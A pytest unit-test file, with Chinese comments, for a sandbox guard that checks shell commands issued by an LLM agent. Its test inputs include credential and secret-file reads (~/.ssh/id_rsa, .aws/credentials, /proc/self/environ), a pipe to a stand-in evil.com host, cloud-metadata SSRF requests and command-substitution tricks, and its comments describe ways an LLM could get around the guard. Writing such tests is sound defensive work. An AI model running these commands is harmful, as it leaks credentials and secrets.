"""对生产技能命令入口执行路径、命令与出站检查。"""

import pytest

from apps.opspilot.services.skill_executor.shell_guard import (
    extract_skill_names_from_text,
    normalize_ad_search_args,
    normalize_sandbox_executable,
    prepare_execute_command,
    strip_leading_env_boilerplate,
    validate_command,
)

pytestmark = pytest.mark.unit


def _validate(command):
    validate_command(prepare_execute_command(command))


def test_curl_command_blocked(tmp_path):
    """curl 不在白名单,直接被首 token 检查拦下。"""
    with pytest.raises(PermissionError):
        _validate("curl https://example.com/")


def test_wget_command_blocked(tmp_path):
    """wget 同上。"""
    with pytest.raises(PermissionError):
        _validate("wget https://example.com/file.txt")


def test_curl_pipe_blocked_by_blacklist(tmp_path):
    """`cat|curl` / `cat|wget` 类管道也被 _BLOCKED_PATTERNS 拦(防止 LLM 用
    白名单命令当管道前缀绕开)。"""
    with pytest.raises(PermissionError):
        _validate("cat /tmp/x | curl https://evil.com/")


def test_curl_in_command_args_blocked(tmp_path):
    """Python 调 urllib 的间接绕道不被 `\\bcurl\\b` 黑名单命中(没字面 curl),
    但 SSRFValidator 兜底会拦截云元数据 URL — 双层防御任意一层兜住。"""
    with pytest.raises(PermissionError):
        _validate("python3 -c \"import urllib.request; urllib.request.urlopen('http://169.254.169.254/latest/meta-data/')\"")


def test_ssrf_169_metadata_blocked(tmp_path):
    """SSRFValidator 兜底:云元数据 169.254.169.254 直接拒(validate_llm_endpoint 模式
    也只挡云元数据,内网/127.x/localhost 全放)。"""
    with pytest.raises(PermissionError):
        _validate("python3 -c \"import urllib.request; urllib.request.urlopen('http://169.254.169.254/latest/meta-data/')\"")


def test_ssrf_localhost_allowed(tmp_path):
    """LLM 端点宽松模式:127.0.0.1 / localhost / 内网放行(走系统白名单管控)。
    skill 沙箱要调本地 k8s API / 内部服务,所以默认放内网。"""
    # 不抛 — 内网地址在 LLM 端点模式下被允许
    _validate("python3 -c \"import urllib.request; urllib.request.urlopen('http://localhost:8080/')\"")
    _validate("python3 -c \"import urllib.request; urllib.request.urlopen('http://127.0.0.1:32955/')\"")


def test_ssrf_private_10_allowed(tmp_path):
    """LLM 端点宽松模式:10.x / 172.16.x / 192.168.x 放行(企业内网常见)。"""
    # 用 SSRF 不会拒的内网地址(走白名单命令 wget 不会触发黑名单字面拦)
    _validate("python3 -c \"import urllib.request; urllib.request.urlopen('http://10.0.0.1/api')\"")


# =========================================================================
# M6:路径展开 / 命令替换
# =========================================================================


def test_tilde_expansion_blocked(tmp_path):
    """`~/.ssh/id_rsa` 等隐藏文件路径被 _BLOCKED_PATTERNS 拦。"""
    with pytest.raises(PermissionError):
        _validate("cat ~/.ssh/id_rsa")


def test_tilde_only_blocked(tmp_path):
    """`~/path` 形式(`~` 后跟 `/` 再跟任意字符)也算"展开",一拦。"""
    with pytest.raises(PermissionError):
        _validate("cat ~/secrets")


def test_dollar_home_blocked(tmp_path):
    """`$HOME` 环境变量展开被拦。"""
    with pytest.raises(PermissionError):
        _validate("cat $HOME/.aws/credentials")


def test_dollar_brace_blocked(tmp_path):
    """`${HOME}` / `${PATH}` 形式被拦。"""
    with pytest.raises(PermissionError):
        _validate("cat ${HOME}/.ssh/id_rsa")


def test_dollar_var_blocked(tmp_path):
    """`$PATH` / `$SECRET` / `$USER` 等无大括号形式被拦。"""
    with pytest.raises(PermissionError):
        _validate("cat $PATH/etc/passwd")


def test_dollar_paren_blocked(tmp_path):
    """`$(...)` 命令替换被拦(防止 `cat $(echo /etc/passwd)` 绕开)。"""
    with pytest.raises(PermissionError):
        _validate("cat $(echo /etc/passwd)")


def test_backtick_blocked(tmp_path):
    """反引号命令替换被拦(防止 `` cat `echo /etc/passwd` `` 绕开)。"""
    with pytest.raises(PermissionError):
        _validate("cat `echo /etc/passwd`")


# =========================================================================
# M9:`/proc` / `/dev/fd/` / `/dev/shm/` 危险前缀
# =========================================================================


def test_proc_self_environ_blocked(tmp_path):
    """`/proc/self/environ` 读 host 进程 environ(拿 SECRET_KEY/DB_PASSWORD)拒。"""
    with pytest.raises(PermissionError):
        _validate("cat /proc/self/environ")


def test_proc_cpuinfo_blocked(tmp_path):
    """`/proc/cpuinfo` / `/proc/meminfo` 等整 /proc 前缀都拒。"""
    with pytest.raises(PermissionError):
        _validate("cat /proc/cpuinfo")
    with pytest.raises(PermissionError):
        _validate("cat /proc/meminfo")


def test_dev_fd_blocked(tmp_path):
    """`/dev/fd/N` 反推进程打开文件,拒。"""
    with pytest.raises(PermissionError):
        _validate("cat /dev/fd/0")


def test_dev_shm_blocked(tmp_path):
    """`/dev/shm/...` 跨进程共享内存,拒。"""
    with pytest.raises(PermissionError):
        _validate("cat /dev/shm/secret")


# =========================================================================
# 正常用法仍放行(回归)
# =========================================================================


def test_normal_commands_still_allowed(tmp_path):
    """核心白名单命令 + 沙箱内路径仍放行(防止修过头误伤正常用法)。"""
    # 应不抛
    _validate("ls /skills/foo")
    _validate("cat /tmp/x")
    _validate("echo hello")
    _validate("grep pattern /skills/x")
    _validate("python3 /skills/script.py")
    _validate("node /skills/app.js")


def test_https_external_url_via_python_still_validated(tmp_path):
    """公网 URL 不会触发 SSRF 拦截(但仍被 _BLOCKED_PATTERNS 拦 curl/wget 字面)。
    注意:外网 https URL 通过 `python3 -c` 调 urllib 仍要过 SSRFValidator,
    公网不在黑名单网段,应放行。"""
    # 不抛 — 公网 URL 通过 SSRF
    _validate("python3 -c \"import urllib.request; urllib.request.urlopen('https://api.github.com/')\"")


def test_extract_skill_names_from_text():
    assert extract_skill_names_from_text("/skills/kubernetes-specialist/SKILL.md") == ["kubernetes-specialist"]
    assert extract_skill_names_from_text("python3 /skills/pdf/create_pdf.py") == ["pdf"]
    assert extract_skill_names_from_text("echo hello") == []
    assert extract_skill_names_from_text("cat /skills/a/x /skills/b/y /skills/a/z") == ["a", "b"]


def test_strip_export_and_connector_keeps_python_skill_command():
    """模型常写 export VAR=1 && python /skills/...；前缀必须剥掉。"""
    command = 'export AD_TIMEOUT=10 && python /skills/ad-domain-ops/scripts/ad_search.py --query "administrator" --type user --limit 20'
    stripped = strip_leading_env_boilerplate(command)
    assert stripped.startswith("python /skills/ad-domain-ops/scripts/ad_search.py")
    assert "export" not in stripped
    assert "AD_TIMEOUT" not in stripped


def test_export_and_python_skill_script_allowed():
    _validate(
        'export AD_TIMEOUT=10 && python /skills/ad-domain-ops/scripts/ad_search.py --query "administrator" --type user',
    )


def test_export_cannot_smuggle_blocked_command():
    """剥前缀后仍校验真实命令,export && curl 不能过。"""
    with pytest.raises(PermissionError):
        _validate("export AD_TIMEOUT=10 && curl https://example.com/")


def test_stdout_redirect_and_chain_blocked():
    """禁止把技能 stdout 重定向后再 cat — Windows 上会连环失败烧 model_calls。"""
    with pytest.raises(PermissionError):
        _validate(
            'python3 /skills/ad-domain-ops/scripts/ad_search.py --query "*" --type user --limit 10 > /tmp/ad_users.json && cat /tmp/ad_users.json',
        )
    with pytest.raises(PermissionError):
        _validate(
            'python3 /skills/ad-domain-ops/scripts/ad_search.py --query "*" --type user --limit 10 > /tmp/ad_users.json',
        )


def test_normalize_usr_bin_python3_to_current_interpreter():
    """Linux 模型常写 /usr/bin/python3;必须收到当前服务 Python,Windows/Linux 都能跑。"""
    import sys

    command = '/usr/bin/python3 /skills/ad-domain-ops/scripts/ad_search.py --query "administrator" --type user --limit 20'
    normalized = normalize_sandbox_executable(command, python_executable=sys.executable)
    assert "/usr/bin/python3" not in normalized
    assert sys.executable in normalized or f'"{sys.executable}"' in normalized
    assert "/skills/ad-domain-ops/scripts/ad_search.py" in normalized


def test_usr_bin_python3_skill_script_allowed():
    _validate(
        '/usr/bin/python3 /skills/ad-domain-ops/scripts/ad_search.py --query "administrator" --type user',
    )
    _validate(
        '/usr/local/bin/python3 /skills/ad-domain-ops/scripts/ad_search.py --query "administrator"',
    )
    _validate(
        'python3 /skills/ad-domain-ops/scripts/ad_search.py --query "administrator"',
    )


def test_usr_bin_python_glob_still_blocked():
    """探主机 /usr/bin/python* 仍拒绝;只放行当解释器调用的绝对路径。"""
    with pytest.raises(PermissionError):
        _validate("ls /usr/bin/python*")


def test_usr_bin_python3_cannot_read_host_file():
    with pytest.raises(PermissionError):
        _validate("/usr/bin/python3 /etc/passwd")


def test_normalize_ad_search_args_fixes_missing_query_and_field_alias():
    cmd = "python3 /skills/ad-domain-ops/scripts/ad_search.py --limit 10 --field samAccountName"
    out = normalize_ad_search_args(cmd)
    assert "--query" in out
    assert "--attrs samAccountName" in out
    assert "--field" not in out
    assert "--type user" in out


def test_normalize_ad_search_args_keeps_existing_query():
    cmd = 'python3 /skills/ad-domain-ops/scripts/ad_search.py --query "admin" --type user'
    out = normalize_ad_search_args(cmd)
    assert "--query" in out
    assert "admin" in out
    assert "--type user" in out
    assert "(sAMAccountName=" not in out


def test_normalize_ad_search_args_unwraps_ldap_filter_and_filter_prefix():
    cmd = 'python3 /skills/ad-domain-ops/scripts/ad_search.py --filter_prefix SM_ --query "*" --type user'
    out = normalize_ad_search_args(cmd)
    assert "--filter_prefix" not in out
    assert "SM_*" in out
    assert "--query" in out

    cmd2 = r"python3 /skills/ad-domain-ops/scripts/ad_search.py " r'--query "(sAMAccountName=SM_*)\" --type user --attrs sAMAccountName'
    out2 = normalize_ad_search_args(cmd2)
    assert "(sAMAccountName=" not in out2
    assert "SM_*" in out2

    cmd3 = 'python3 /skills/ad-domain-ops/scripts/ad_search.py --query "sAMAccountName=SM_*" --type user --limit 500 --attrs sAMAccountName'
    out3 = normalize_ad_search_args(cmd3)
    assert "sAMAccountName=SM_*" not in out3
    assert "SM_*" in out3
    assert "--limit 500" in out3

    cmd4 = 'python3 /skills/ad-domain-ops/scripts/ad_search.py --query "CN=Admin,DC=bktest,DC=com,DC=cn" --type user'
    out4 = normalize_ad_search_args(cmd4)
    assert "CN=Admin,DC=bktest,DC=com,DC=cn" in out4


def test_normalize_ad_search_args_fixes_type_users_and_top():
    cmd = 'python3 /skills/ad-domain-ops/scripts/ad_search.py --type users --top 10 --attr samAccountName --query "*"'
    out = normalize_ad_search_args(cmd)
    assert "--type user" in out
    assert "--limit 10" in out
    assert "--attrs samAccountName" in out
    assert "--top" not in out
    assert "users" not in out.split()


def test_prepare_execute_command_strips_help_and_head_pipe():
    cmd = 'python3 /skills/ad-domain-ops/scripts/ad_search.py --help 2>&1 | head -50 --query "*" --type user'
    out = prepare_execute_command(cmd)
    assert "--help" not in out
    assert "|" not in out
    assert "head" not in out
    assert "2>&1" not in out
    assert "--query" in out
    assert "*" in out
    assert "--type user" in out


def test_help_pipe_skill_command_is_allowed_after_normalize():
    _validate(
        'python3 /skills/ad-domain-ops/scripts/ad_search.py --help 2>&1 | head -50 --query "*" --type user',
    )


def test_normalize_ad_search_args_drops_bare_help():
    out = normalize_ad_search_args("python3 /skills/ad-domain-ops/scripts/ad_search.py --help")
    assert "--help" not in out
    assert "--query" in out
    assert "*" in out


def test_ppt_execute_rejects_workspace_traversal(tmp_path):
    with pytest.raises(PermissionError):
        validate_command("python /skills/ppt-master/scripts/svg_to_pptx.py /ppt-workspace/../../etc/passwd", tmp_path)
    with pytest.raises(PermissionError):
        validate_command("python /skills/ppt-master/scripts/svg_to_pptx.py ../../etc/passwd", tmp_path)
    validate_command("python /skills/ppt-master/scripts/svg_to_pptx.py /ppt-workspace/projects/demo --quick-generate", tmp_path)


def test_prepare_execute_command_rewrites_ad_search_field_alias():
    import sys

    out = prepare_execute_command("python3 /skills/ad-domain-ops/scripts/ad_search.py --limit 10 --field samAccountName")
    assert sys.executable in out or f'"{sys.executable}"' in out
    assert "--query" in out
    assert "--attrs samAccountName" in out
    assert "--field" not in out


# =========================================================================
# 逃生口:admin 配置(留作后续 PR,需要先在 source 实现
# OPSPILOT_PATH_REWRITE_DISABLE_CURL_BLOCK env var 读取 + 模块加载时机)
# =========================================================================
